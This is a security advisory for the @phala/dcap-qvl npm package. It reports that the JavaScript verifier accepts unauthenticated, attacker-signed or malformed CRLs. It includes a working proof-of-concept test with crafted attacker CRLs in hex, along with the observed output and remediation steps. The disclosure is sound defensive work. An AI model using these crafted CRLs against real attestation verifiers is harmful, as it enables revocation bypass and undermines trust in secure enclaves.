---
id: "ghsa-2cjj-h43h-m6xj"
title: "GHSA-2cjj-h43h-m6xj: dcap-qvl: Unauthenticated CRL handling in the JavaScript verifier allows DCAP certificate-revocation bypass"
aliases:
  - "GHSA-2cjj-h43h-m6xj"
  - "CVE-2026-102355"
order: 79738791
ghsa:
  id: "GHSA-2cjj-h43h-m6xj"
  severity: "HIGH"
  published: "2026-12-08T21:19:00Z"
  modified: "2026-12-08T21:19:01Z"
  ecosystems:
    - "npm"
  packages:
    - "@phala/dcap-qvl"
  cwes:
    - "CWE-295"
    - "CWE-299"
---

# GHSA-2cjj-h43h-m6xj: dcap-qvl: Unauthenticated CRL handling in the JavaScript verifier allows DCAP certificate-revocation bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-2cjj-h43h-m6xj |
| Aliases | CVE-2026-102355 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:L/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-295](https://cwe.mitre.org/data/definitions/295.html), [CWE-299](https://cwe.mitre.org/data/definitions/299.html) |
| Published | 2026-12-08T21:19:00Z |
| Modified | 2026-12-08T21:19:01Z |
| Reviewed by GitHub | 2026-12-08T21:19:00Z |
| Published by NVD | 2026-12-07T19:17:27Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @phala/dcap-qvl | introduced 0, fixed 0.5.3 | \<= 0.5.2 |

## Details

#### Summary

The pure-JavaScript `@phala/dcap-qvl` verifier does not authenticate the CRLs supplied in DCAP collateral. It decodes each CRL and scans `revokedCertificates`, but it never verifies the CRL signature, never validates the CRL issuer or uses the `pck_crl_issuer_chain` the fetcher already returns, and never enforces `thisUpdate`/`nextUpdate`. It also fails open on malformed CRLs. A consumer that lets attacker-influenced collateral reach `verify()` therefore lets the attacker choose the revocation result: a well-formed CRL signed by any key is accepted, and the accept/reject outcome flips solely on whether the attacker lists the target certificate serial.

The Rust verifier in the same repository enforces revocation strictly via webpki (deny-unknown-status, enforce-expiration), so this is a JavaScript port gap, not an intended policy choice.

#### Affected component

- Package: `@phala/dcap-qvl` (npm), pure-JavaScript verifier
- Files: `dcap-qvl-js/src/verify.js`, `dcap-qvl-js/src/utils.js`
- Reviewed at commit `9bffe30b4da53acc05f2e3a36fafc0f6418973b8`; latest published npm version `0.5.2`

#### Root cause

`checkSingleCertCrl()` (`dcap-qvl-js/src/verify.js:561-588`) and `checkCrlRevocation()` (`dcap-qvl-js/src/utils.js:373-399`) decode each CRL and compare certificate serials against `revokedCertificates`, throwing only on a serial match. Neither:

- verifies the CRL signature,
- validates the CRL issuer or consumes `pck_crl_issuer_chain` (which the collateral fetcher populates from the `SGX-PCK-CRL-Issuer-Chain` header at `dcap-qvl-js/src/collateral.js:232,308`),
- enforces `thisUpdate` / `nextUpdate` (parsed by the ASN.1 schema at `dcap-qvl-js/src/utils.js:91-108` but never read),
- fails closed on malformed CRLs (the `catch` blocks re-throw only the synthetic `'Certificate is revoked'` error and ignore all decode failures).

The same file authenticates certificate chains (`utils.js:337`, `:353`) and enforces certificate validity windows (`:341-344`, `:357-359`). Only the CRL path is unauthenticated.

The Rust reference enforces revocation at `dcap-qvl/src/utils.rs:143-152`:

```rust
let revocation = builder
    .with_depth(webpki::RevocationCheckDepth::Chain)
    .with_status_policy(webpki::UnknownStatusPolicy::Deny)
    .with_expiration_policy(webpki::ExpirationPolicy::Enforce)
    .build();
```

#### Impact

Whenever a consumer lets attacker-influenced collateral reach `verify(rawQuote, collateral, nowSecs)` -- untrusted prover/relay-supplied collateral, a compromised or custom PCCS endpoint, an attacker-writable collateral cache, or a browser verifier using an application-configured source -- the attacker controls the revocation decision. The other collateral elements (TCB Info, QE Identity, the PCK certificate chain) are Intel-signature-verified and cannot be substituted; the CRL is the sole unauthenticated element.

Severity: Medium. `@phala/dcap-qvl` isn't imported by `dstack` or `trust-center` (trust-center uses the Rust CLI), so this concerns the published JavaScript verifier's revocation contract and its external consumers rather than a confirmed first-party production path. The impact rises for any integration that uses this verifier to gate secret release, custody, or private inference.

#### Proof of concept

Self-contained. It uses the repository's bundled TDX quote and collateral, extracts the real sample PCK serial from the quote, and mutates only the `pck_crl` collateral field. Save as `dcap-qvl-js/tests/pf2-unauthenticated-crl.test.js` and run `npm test` in `dcap-qvl-js`:

```js
// PoC for PF-2: unauthenticated CRL handling in @phala/dcap-qvl.
//
// This test uses the repository's bundled TDX quote and collateral. It does not
// generate a synthetic quote and does not modify any quote signature input. Only
// the collateral CRL fields are changed.
//
// The attacker CRLs below were generated under an attacker-owned EC CA with fixed
// CRL timestamps inside the sample's validity window. They are not Intel CRLs
// and are not signed by any issuer in pck_crl_issuer_chain. A correct verifier
// should reject both before using their contents. The affected JavaScript verifier
// instead accepts or rejects based solely on whether the attacker chose to include
// the target PCK certificate serial in the unauthenticated CRL body.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { verify } = require('../src');
const { Quote } = require('../src/quote');
const utils = require('../src/utils');

const SAMPLE = path.join(__dirname, '..', '..', 'sample');
const TDX_QUOTE = fs.readFileSync(path.join(SAMPLE, 'tdx_quote'));
const TDX_COLLATERAL = JSON.parse(
    fs.readFileSync(path.join(SAMPLE, 'tdx_quote_collateral.json'), 'utf8')
);

// Inside the sample's TCB/collateral validity window.
const NOW_SECS = 1751000000; // 2025-06-27T03:06:40Z

const SAMPLE_PCK_SERIAL_HEX = '3c16ed54eacbb4ced072be72630c85788cf46e36';

const ATTACKER_EMPTY_PCK_CRL_HEX =
    '3081b93062020101300a06082a8648ce3d04030230223120301e06035504030c175046322041747461636b65722043524c20497373756572170d3235303632363030303030305a170d3235303732363030303030305aa00f300d300b0603551d14040402021000300a06082a8648ce3d040302034700304402204d4fcf9d42f6090bbf64f705f01b5c22caab765a37262006c997c179e47cd72c02205fc43408e1ae5e670502f47d0b49a8cd4d9d85a10c40e40b065dc96096d031ef';

const ATTACKER_REVOKING_PCK_CRL_HEX =
    '3081e530818b020101300a06082a8648ce3d04030230223120301e06035504030c175046322041747461636b65722043524c20497373756572170d3235303632363030303030305a170d3235303732363030303030305a3027302502143c16ed54eacbb4ced072be72630c85788cf46e36170d3235303632363030303030305aa00f300d300b0603551d14040402021001300a06082a8648ce3d0403020349003046022100a5d942878f70ea8a063859b4d08077c86acad770c8fd9272749ae1c4839e50ac02210092f3bd828f4300c55da3d763ad07caa04a93abd5ba51d5d6d63447d951066487';

function clone(obj) {
    return JSON.parse(JSON.stringify(obj));
}

function samplePckSerialHex() {
    const leafCert = utils.extractCerts(Quote.parse(TDX_QUOTE).rawCertChain())[0];
    const decoded = utils.Certificate.decode(leafCert, 'der');
    return decoded.tbsCertificate.serialNumber.toString(16);
}

function verifyWithPckCrl(pckCrlHex) {
    const tampered = clone(TDX_COLLATERAL);
    tampered.pck_crl = pckCrlHex;
    return verify(TDX_QUOTE, tampered, NOW_SECS);
}

test('PF-2 baseline: bundled quote and collateral verify successfully', () => {
    const report = verify(TDX_QUOTE, TDX_COLLATERAL, NOW_SECS);
    assert.equal(report.status, 'UpToDate');
    console.log('baseline ACCEPTED', report.status);
});

test('PF-2 setup: attacker CRL contains the real sample PCK serial', () => {
    assert.equal(samplePckSerialHex(), SAMPLE_PCK_SERIAL_HEX);

    const emptyCrl = utils.CertificateList.decode(
        Buffer.from(ATTACKER_EMPTY_PCK_CRL_HEX, 'hex'),
        'der',
    );
    assert.equal(emptyCrl.tbsCertList.revokedCertificates, undefined);

    const revokingCrl = utils.CertificateList.decode(
        Buffer.from(ATTACKER_REVOKING_PCK_CRL_HEX, 'hex'),
        'der',
    );
    assert.equal(revokingCrl.tbsCertList.revokedCertificates.length, 1);
    assert.equal(
        revokingCrl.tbsCertList.revokedCertificates[0].userCertificate.toString(16),
        SAMPLE_PCK_SERIAL_HEX,
    );
});

test('PF-2 impact: attacker-signed empty PCK CRL is accepted as authoritative', () => {
    const report = verifyWithPckCrl(ATTACKER_EMPTY_PCK_CRL_HEX);
    assert.equal(report.status, 'UpToDate');
    console.log('attacker empty pck_crl ACCEPTED', report.status);
});

test('PF-2 impact: attacker-signed PCK CRL with target serial flips the decision', () => {
    assert.throws(
        () => verifyWithPckCrl(ATTACKER_REVOKING_PCK_CRL_HEX),
        /Certificate is revoked/,
    );
    console.log('attacker pck_crl with sample PCK serial REJECTED Certificate is revoked');
});

test('PF-2 control: corrupting the original PCK CRL signature is still accepted', () => {
    const tampered = clone(TDX_COLLATERAL);
    const crl = Buffer.from(tampered.pck_crl, 'hex');
    crl[crl.length - 1] ^= 0x01;
    tampered.pck_crl = crl.toString('hex');

    const report = verify(TDX_QUOTE, tampered, NOW_SECS);
    assert.equal(report.status, 'UpToDate');
    console.log('original pck_crl signature byte corrupted ACCEPTED', report.status);
});

test('PF-2 control: pck_crl_issuer_chain is ignored by verification', () => {
    const tampered = clone(TDX_COLLATERAL);
    tampered.pck_crl_issuer_chain = 'not a certificate chain';

    const report = verify(TDX_QUOTE, tampered, NOW_SECS);
    assert.equal(report.status, 'UpToDate');
    console.log('pck_crl_issuer_chain replaced ACCEPTED', report.status);
});

test('PF-2 supporting evidence: malformed PCK CRL fails open', () => {
    const report = verifyWithPckCrl('00010203deadbeef');
    assert.equal(report.status, 'UpToDate');
    console.log('malformed pck_crl ACCEPTED', report.status);
});
```

Observed output at `9bffe30b4da53acc05f2e3a36fafc0f6418973b8` (independently reproduced):

```text
baseline ACCEPTED UpToDate
attacker empty pck_crl ACCEPTED UpToDate
attacker pck_crl with sample PCK serial REJECTED Certificate is revoked
original pck_crl signature byte corrupted ACCEPTED UpToDate
pck_crl_issuer_chain replaced ACCEPTED UpToDate
malformed pck_crl ACCEPTED UpToDate
tests 11 / pass 11 / fail 0
```

The attacker-signed empty CRL is accepted and the attacker-signed CRL containing the sample PCK serial is rejected, so the trust decision flips purely on attacker-chosen, unauthenticated CRL contents. Corrupting the real CRL's signature byte is still accepted (the signature is never checked); replacing `pck_crl_issuer_chain` has no effect (it is never consumed).

#### Remediation

Match the Rust verifier's fail-closed revocation semantics:

1. Verify each CRL signature against its expected issuer certificate.
2. Validate the PCK CRL issuer chain using `pck_crl_issuer_chain` and bind `pck_crl` to that issuer.
3. Enforce `thisUpdate` / `nextUpdate` using `nowSecs`.
4. Reject missing, malformed, expired, wrong-issuer, wrong-signature, or otherwise unverifiable CRLs instead of ignoring decode errors.
5. Prefer a vetted PKI/CRL validation implementation over bespoke ASN.1 parsing plus serial scanning.

---

Reported in good faith by Rahul Saxena, Bluethroat Labs.

Bluethroat Labs: bluethroatlabs.com | x.com/bluethroat_labs

## References

- WEB: <https://github.com/Phala-Network/dcap-qvl/security/advisories/GHSA-2cjj-h43h-m6xj>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102355>
- WEB: <https://github.com/Phala-Network/dcap-qvl/commit/7a4ffe5c0d135b562e8f8942b4571fe5999cd964>
- PACKAGE: <https://github.com/Phala-Network/dcap-qvl>
- WEB: <https://github.com/Phala-Network/dcap-qvl/releases/tag/npm-v0.5.3>
